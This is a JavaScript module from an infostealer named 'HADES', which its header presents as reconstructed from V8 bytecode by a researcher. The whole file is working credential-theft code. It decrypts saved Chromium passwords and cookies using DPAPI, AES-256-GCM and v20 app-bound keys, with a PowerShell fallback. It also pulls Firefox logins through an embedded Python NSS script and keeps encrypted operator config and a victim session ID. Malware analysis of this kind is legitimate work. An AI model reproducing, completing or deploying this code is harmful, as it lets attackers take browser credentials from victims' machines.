
/**
 * encryption.js
 * HADES Infostealer — Encryption / Decryption Routines
 * Reconstructed from V8 bytecode string extraction (2026-06-21)
 * Researcher: nulled_ash
 *
 * Handles:
 *  - Windows DPAPI decryption (CryptUnprotectData)
 *  - Chromium v10 AES-256-GCM credential decryption
 *  - Chromium v20 app-bound encrypted key decryption (Chrome 127+)
 *  - Firefox NSS-based logins.json decryption
 *  - seco-file local encrypted storage (operator config)
 */

'use strict';
const crypto = require('crypto');
const path   = require('path');
const os     = require('os');
const fs     = require('fs');
const { execSync } = require('child_process');

// ── DPAPI (Windows native) ────────────────────────────────────────────────────
// datavault-win is the bundled native addon that wraps CryptUnprotectData
let datavault;
try {
  datavault = require('./datavault-win');
} catch (e) {
  datavault = null;
}

function decryptDPAPI(encryptedBuffer) {
  try {
    if (datavault) {
      return datavault.decryptSync(encryptedBuffer);
    }
    // Fallback: call PowerShell CryptUnprotectData
    const b64 = encryptedBuffer.toString('base64');
    const cmd = `powershell -NoProfile -NonInteractive -Command "
      Add-Type -AssemblyName System.Security;
      $enc = [System.Convert]::FromBase64String('${b64}');
      $dec = [System.Security.Cryptography.ProtectedData]::Unprotect($enc, $null, 'CurrentUser');
      [System.Convert]::ToBase64String($dec)"`;
    const result = execSync(cmd, { timeout: 10000 }).toString().trim();
    return Buffer.from(result, 'base64');
  } catch (e) {
    return null;
  }
}

// ── Chromium v10 AES-256-GCM ──────────────────────────────────────────────────
// encrypted_value format: 'v10' (3 bytes) | IV (12 bytes) | ciphertext | tag (16 bytes)
function decryptV10(encryptedValue, masterKey) {
  try {
    const buf  = Buffer.isBuffer(encryptedValue) ? encryptedValue : Buffer.from(encryptedValue);
    const iv   = buf.slice(3, 15);           // bytes 3-14
    const tag  = buf.slice(buf.length - 16); // last 16 bytes
    const data = buf.slice(15, buf.length - 16);
    const decipher = crypto.createDecipheriv('aes-256-gcm', masterKey, iv);
    decipher.setAuthTag(tag);
    return Buffer.concat([decipher.update(data), decipher.final()]);
  } catch (e) {
    // v10 key extraction failed
    return null;
  }
}

// ── Chromium v20 App-Bound Encryption ────────────────────────────────────────
// Chrome 127+ uses NCryptOpenStorageProvider for an additional key protection layer
// The app_bound_encrypted_key in Local State is decrypted via the system NCrypt API
function decryptV20(encryptedKeyBuffer) {
  try {
    // NCrypt unwrap via datavault-win native addon
    if (datavault && datavault.decryptAppBound) {
      return datavault.decryptAppBound(encryptedKeyBuffer);
    }
    // Fallback: DPAPI (works if running as same user)
    return decryptDPAPI(encryptedKeyBuffer);
  } catch (e) {
    // v20 key extraction failed
    return null;
  }
}

// ── Firefox NSS Decryption ────────────────────────────────────────────────────
// Reads logins.json, decrypts with key4.db via NSS (nss3.dll)
// Calls NSS_Shutdown after use to release library handle
function decryptFF(profilePath) {
  const passwords = [];
  try {
    const loginsPath = path.join(profilePath, 'logins.json');
    const key4Path   = path.join(profilePath, 'key4.db');
    if (!fs.existsSync(loginsPath) || !fs.existsSync(key4Path)) return passwords;

    // Use Python with python-nss or ctypes to call libnss3
    const script = `
import json, base64, ctypes, os, sqlite3, sys

profile = r'${profilePath.replace(/\\/g, '/')}'
nss3 = ctypes.CDLL('nss3.dll')
nss3.NSS_Init(profile.encode())

class SECItem(ctypes.Structure):
    _fields_ = [('type', ctypes.c_uint), ('data', ctypes.POINTER(ctypes.c_ubyte)), ('len', ctypes.c_uint)]

with open(os.path.join(profile, 'logins.json')) as f:
    logins = json.load(f)['logins']

results = []
for login in logins:
    for field in [('encryptedUsername', 'username'), ('encryptedPassword', 'password')]:
        enc = base64.b64decode(login[field[0]])
        inp = SECItem(0, ctypes.cast(ctypes.c_char_p(enc), ctypes.POINTER(ctypes.c_ubyte)), len(enc))
        out = SECItem()
        if nss3.PK11SDR_Decrypt(ctypes.byref(inp), ctypes.byref(out), None) == 0:
            val = ctypes.string_at(out.data, out.len).decode('utf-8', errors='replace')
            login[field[1]] = val
    results.append({'url': login.get('hostname',''), 'username': login.get('username',''), 'password': login.get('password','')})

nss3.NSS_Shutdown()
print(json.dumps(results))
`;
    const result = execSync(`python3 -c "${script.replace(/"/g, '\\"')}"`, { timeout: 15000 }).toString();
    const parsed = JSON.parse(result);
    return parsed.map(p => ({ browser: 'Firefox', ...p }));
  } catch (e) {
    return passwords;
  }
}

// ── seco-file encrypted local storage ────────────────────────────────────────
// Used for storing operator config, victim session ID, and runtime state
// seco-file uses AES encryption with a derived key
function loadSecureConfig(configPath, key) {
  try {
    const seco = require('seco-file');
    return seco.readSync(configPath, key);
  } catch (e) {
    return null;
  }
}

function saveSecureConfig(configPath, key, data) {
  try {
    const seco = require('seco-file');
    seco.writeSync(configPath, key, data);
    return true;
  } catch (e) {
    return false;
  }
}

module.exports = {
  decryptDPAPI,
  decryptV10,
  decryptV20,
  decryptFF,
  loadSecureConfig,
  saveSecureConfig,
};
